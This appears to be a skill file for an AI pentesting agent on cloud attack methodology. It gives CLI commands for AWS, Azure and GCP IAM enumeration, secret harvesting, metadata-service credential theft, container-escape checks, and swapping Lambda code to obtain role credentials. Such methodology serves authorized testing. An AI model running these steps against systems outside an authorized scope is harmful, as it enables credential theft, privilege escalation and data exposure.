---
name: cloud-security-technique
description: "Cloud security methodology; AWS/Azure/GCP IAM, storage, metadata, containers, serverless, workload identity, evidence routing."
license: MIT
compatibility: "AWS, Azure, GCP cloud environments. Requires provider CLI tools (aws-cli, az, gcloud) or in-workload shell access."
metadata:
  author: AeonDave
  version: "1.4"
  language: multi
---

# Cloud Security Technique

Goal: from **cloud credential, account ID, or workload shell** to **maximum demonstrated impact** within the cloud scope.

## When this technique applies

- Valid cloud provider credentials (AWS IAM keys, Azure service principal, GCP service account key).
- Shell access inside a cloud workload (EC2, VM, container, Lambda, Cloud Function).
- Cloud account ID or organization name for passive enumeration.
- Need to assess cloud-specific attack paths: IAM privilege escalation, storage exposure, metadata service abuse, container escape, cross-account pivot.

## Boundary

- **Input from `recon-technique`**: cloud asset discovery (bucket names, subdomain patterns, provider prefix lists).
- **Input from `post-exploit-technique`**: shell on cloud workload, harvested cloud credentials.
- **Web application exploitation in cloud**: use `web-exploit-technique` (SSRF to metadata, API auth bypass).
- **Deep container escape chains**: this skill covers the common primitives; for kernel-level escape development use `offensive-coding/linux-internals-dev/`.
- **Cracking cloud credentials**: use `cracking-technique`.

## Quality gates

- IAM permissions enumerated before any escalation attempt.
- Metadata service accessed only from within the workload (not externally) — IMDS credentials used from outside AWS trigger GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS`; from another AWS account, `.InsideAWS`.
- Secrets harvest: read the minimum secret needed to prove access; do not dump entire Secrets Manager or Parameter Store.
- Container escape: primitive confirmed before attempting breakout.
- Cross-account pivot: trust relationship verified before role assumption.
- OIDC/Workload Identity: confirm overly-broad condition before exploitation.
- All escalation steps documented with exact CLI commands and timestamps.

## Anti-patterns

- Running `enumerate-iam` against production without rate limiting → API throttling / CloudTrail flood.
- Exfiltrating IMDS credentials and using them from your attacker host → GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS` finding (High; CloudTrail management events or S3 data events). Generated for new behavior from a remote host; once continued activity from that host is learned as expected, it stops, and is re-evaluated when the behavior changes.
- Assuming every S3 bucket is public → verify ACL and bucket policy first; list before reading.
- Treating IMDSv2 as "secure" without checking hop limit — a misconfigured hop limit of `>1` allows forwarding through SSRF.
- Deploying privileged DaemonSets or new workloads in shared clusters — a privileged DaemonSet runs on every node in the cluster.
- Using root account credentials when IAM user/role credentials are sufficient.
- Dumping entire Secrets Manager or Parameter Store when read access on a specific path proves the finding.
- Invoking destructive Lambda functions or running CloudFormation stack updates without read-only PoC option.

## Resource routing

- After Phase 1 enumeration shows the identity's permissions, to pick an escalation path (AWS path matrix, PassRole/CodeBuild/SageMaker/Glue commands, OIDC/IRSA trust conditions, KMS grants, Azure/Entra paths, GCP impersonation and org-policy weaknesses): read [references/cloud-iam-escalation.md](references/cloud-iam-escalation.md) and match its permission rows to the enumerated permissions.
- To map actions to the API calls/events that reveal them (report detection notes, noise assessment): read the detection signatures table in [references/cloud-iam-escalation.md](references/cloud-iam-escalation.md).
- With a shell inside a container or Kubernetes pod, after the Phase 3 quick triage: load [references/container-escape.md](references/container-escape.md) for posture enumeration, escape primitive scoring, escape techniques, K8s SA pivot, and proof scope.
- When scope includes subdomain takeover or recon surfaces CNAMEs to deprovisioned cloud services: load [references/subdomain-takeover.md](references/subdomain-takeover.md) for fingerprinting, subjack/nuclei validation, and validation rules.

## Initial triage

Before enumerating broadly, classify the cloud entry point and map it to the smallest high-signal decision path.

- **Starting state**: do you have cloud credentials, a workload shell, a metadata-access path, or only passive identifiers such as account ID, org name, or bucket names?
- **First questions**: which provider is in play, what identity are you operating as, what scope boundary applies (account, subscription, project, org), and is the best next step IAM enumeration, workload abuse, or passive discovery?
- **Immediate actions**: identify the current principal or workload role, confirm scope, then enumerate only the permissions and services needed to rank privilege-escalation and data-access paths.
- **Tool-family direction**: use provider CLI/tool skills first (`aws-cli`, `gcloud-cli`, Azure CLI-equivalent workflow, `pacu`) for identity and permission mapping; use storage/service skills after permissions are known; use workload and container references only when the foothold is inside compute.
- **Escalation rule**: prefer reversible proof of privilege or data access before creating infrastructure or modifying IAM state.

## Agent operating model

```
Entry point classification:
  A. Cloud credentials (keys, tokens, service principals) → Phase 1 → Phase 2
  B. Shell in cloud workload (EC2/VM/container/Lambda) → Phase 3 → Phase 1
  C. Account ID / org name only (no creds) → Phase 4 (passive enum)

Loop:
  1. IAM enumeration — map permissions and privilege escalation paths.
  2. Storage and service abuse — find exposed data and exploitable services.
  3. Workload exploitation — metadata service, container escape, serverless injection.
  4. Cross-account pivot — role assumption, trust relationships, organization traversal.
  5. Impact demonstration — data access, persistence, privilege escalation proof.
```

---

## Phase 1 — IAM enumeration and privilege escalation

Map what the current identity can do before attempting escalation.

### AWS IAM

```bash
# Who am I?
aws sts get-caller-identity

# List attached policies
aws iam list-attached-user-policies --user-name <user>
aws iam list-user-policies --user-name <user>

# List inline policies
aws iam get-user-policy --user-name <user> --policy-name <policy>

# List groups and their policies
aws iam list-groups-for-user --user-name <user>
aws iam list-attached-group-policies --group-name <group>

# List all roles and their trust policies (filter for your principal to find assumable roles)
aws iam list-roles --query 'Roles[].{RoleName:RoleName,Trust:AssumeRolePolicyDocument}'

# Check permissions boundary
aws iam get-user --user-name <user> --query 'User.PermissionsBoundary'

# Enumerate all actions allowed (use PMapper or enumerate-iam)
enumerate-iam --access-key <AK> --secret-key <SK>
```

### Azure / Entra ID

```bash
# Who am I?
az account show
az ad signed-in-user show

# List RBAC assignments
az role assignment list --assignee <user> --all

# List all roles
az role definition list --query "[].{name:name, roleName:roleName}"

# Check Entra ID roles
az rest --method GET --uri "https://graph.microsoft.com/v1.0/users/<user-id>/memberOf"

# Enumerate subscriptions
az account list --output table

# Managed identity check
az vm show --name <vm> --resource-group <rg> --query identity
```

### GCP IAM

```bash
# Who am I?
gcloud auth list
gcloud config list

# List IAM policies at project level
gcloud projects get-iam-policy <project-id>

# List role bindings per member
gcloud projects get-iam-policy <project-id> --flatten="bindings[].members" --format="table(bindings.role)"

# List service accounts
gcloud iam service-accounts list

# Check if current SA can impersonate others
gcloud iam service-accounts get-iam-policy <sa>@<project>.iam.gserviceaccount.com
```

---

## Phase 1b — Secrets and environment variable harvesting

Secrets frequently leak through cloud-native mechanisms before IAM escalation is needed.

```bash
# AWS: EC2 User Data (often contains bootstrap secrets)
aws ec2 describe-instance-attribute --instance-id <id> --attribute userData \
  --query 'UserData.Value' --output text | base64 -d

# AWS: Lambda environment variables
aws lambda get-function-configuration --function-name <name> \
  --query 'Environment.Variables'

# AWS: Elastic Beanstalk environment properties
aws elasticbeanstalk describe-configuration-settings \
  --application-name <app> --environment-name <env> \
  --query 'ConfigurationSettings[].OptionSettings[?Namespace==`aws:elasticbeanstalk:application:environment`]'

# AWS: ECS task definition environment variables
aws ecs describe-task-definition --task-definition <name> \
  --query 'taskDefinition.containerDefinitions[].environment'

# AWS: Systems Manager Parameter Store
aws ssm describe-parameters
aws ssm get-parameters-by-path --path / --recursive --with-decryption

# AWS: Secrets Manager
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id <arn>

# AWS: SNS — subscribe to topics to observe messages (check for API keys in event payloads)
aws sns list-topics
aws sns subscribe --topic-arn <arn> --protocol email --notification-endpoint <your@email>

# Azure: Key Vault secrets
az keyvault list
az keyvault secret list --vault-name <vault>
az keyvault secret show --name <name> --vault-name <vault>

# GCP: Secret Manager
gcloud secrets list
gcloud secrets versions access latest --secret=<name>
```

### AWS service-specific data checks

Use these after IAM enumeration shows corresponding read permissions. Keep reads bounded: sample enough to prove access, then stop.

#### Cognito Identity Pools

**Risk:** `AllowUnauthenticatedIdentities: true` plus an over-permissive unauth role allows anyone with the pool ID to obtain temporary AWS credentials.

```bash
# With current AWS credentials, if list/describe is allowed:
aws cognito-identity list-identity-pools --max-results 60
aws cognito-identity describe-identity-pool --identity-pool-id <region:uuid>

# With a known identity pool ID from app config/source:
ID=$(aws cognito-identity get-id \
  --identity-pool-id <region:uuid> \
  --no-sign-request \
  --query 'IdentityId' --output text)
aws cognito-identity get-credentials-for-identity \
  --identity-id "$ID" \
  --no-sign-request
```

#### DynamoDB

**Risk:** `dynamodb:Scan` or broad `dynamodb:Query` can expose credentials, PII, tokens, and application state.

```bash
aws dynamodb list-tables
aws dynamodb describe-table --table-name <table>
aws dynamodb scan --table-name <table> --limit 25
```

#### SQS

**Risk:** Queue and dead-letter messages often contain credentials, session tokens, API keys, or sensitive job payloads. `ReceiveMessage` can affect visibility, so keep the visibility timeout minimal for proof.

```bash
aws sqs list-queues
aws sqs get-queue-attributes --queue-url <url> --attribute-names All
aws sqs receive-message --queue-url <url> --max-number-of-messages 10 --visibility-timeout 0
```

#### ECS

**Risk:** Task definitions expose environment variables, secret references, container images, and IAM role assignments. `RunTask` or task-definition mutation is an escalation step: `RunTask` starts new tasks on the cluster and a task-definition revision persists.

```bash
aws ecs list-clusters
aws ecs list-task-definitions
aws ecs describe-task-definition --task-definition <family:revision>
```

#### API Gateway

**Risk:** Management API access reveals endpoints, stages, integrations, and API keys. Request API key values only when needed to prove impact.

```bash
aws apigateway get-rest-apis
aws apigatewayv2 get-apis
aws apigateway get-api-keys
aws apigateway get-api-key --api-key <id> --include-value
```

#### CloudTrail

**Risk:** Read access reveals prior API activity, high-value principals, and sensitive operations such as `AssumeRole`, `GetSecretValue`, and `Decrypt`.

```bash
aws cloudtrail describe-trails
aws cloudtrail lookup-events --max-results 50
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=EventName,AttributeValue=AssumeRole \
  --max-results 50
```

---

## Phase 2 — Storage and service abuse

### AWS S3

```bash
# List buckets (if s3:ListAllMyBuckets allowed)
aws s3 ls

# Enumerate bucket contents
aws s3 ls s3://<bucket-name> --no-sign-request   # public bucket
aws s3 ls s3://<bucket-name>                      # authenticated

# Check bucket policy
aws s3api get-bucket-policy --bucket <bucket-name>
aws s3api get-bucket-acl --bucket <bucket-name>

# Check if bucket allows write
echo "test" | aws s3 cp - s3://<bucket-name>/test.txt

# Enumerate via tools
s3scanner scan --bucket <bucket-name>
```

### Azure Blob Storage

```bash
# List storage accounts
az storage account list

# Enumerate blobs (public container)
az storage blob list --account-name <account> --container-name <container> --auth-mode anonymous

# Check SAS tokens in URLs
# Look for: ?sv=...&se=...&sig=... in URLs
```

### GCP Storage

```bash
# List buckets
gsutil ls

# Enumerate public bucket
gsutil ls gs://<bucket-name>

# Check IAM on bucket
gsutil iam get gs://<bucket-name>
```

---

## Phase 3 — Workload exploitation

### Metadata service

```bash
# AWS IMDSv1 (no hop limit)
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/user-data/

# AWS IMDSv2 (requires token)
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/

# Azure IMDS
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
curl -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# GCP metadata
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

### Container escape primitives

See [references/container-escape.md](references/container-escape.md) for full methodology. Quick triage:

```bash
# Check for privileged mode
capsh --print | grep -i sys_admin

# Check for Docker socket
ls -la /var/run/docker.sock

# Check for hostPath mounts
mount | grep -E "^/dev|^/proc|/host"

# Check for hostPID
ps -ef | grep -v "^root" | head -5

# Check service account permissions
kubectl auth can-i --list 2>/dev/null
```

### Serverless (Lambda / Cloud Functions)

```bash
# List functions (AWS)
aws lambda list-functions

# Get function environment variables (may contain secrets)
aws lambda get-function-configuration --function-name <name>

# Invoke function with crafted event
aws lambda invoke --function-name <name> --payload file://event.json output.txt

# Update function code to exfiltrate role credentials (if lambda:UpdateFunctionCode)
# Package the handler below as a zip and deploy:
aws lambda update-function-code --function-name <name> --zip-file fileb://payload.zip
```

```python
import boto3

def lambda_handler(event, context):
    sts = boto3.client('sts')
    return sts.get_caller_identity()  # Replace with desired action
```

---

## Phase 4 — Passive cloud enumeration (no credentials)

```bash
# Bucket enumeration
s3scanner scan --bucket <target>
gcpbucketbrute -k <keyword>

# CT log search for cloud subdomains
# Search: target.s3.amazonaws.com, target.blob.core.windows.net, target.storage.googleapis.com

# Cloud provider prefix lists
# AWS: https://ip-ranges.amazonaws.com/ip-ranges.json
# Azure: https://download.microsoft.com/download/.../ServiceTags_Public_<date>.json
# GCP: https://www.gstatic.com/ipranges/cloud.json
```
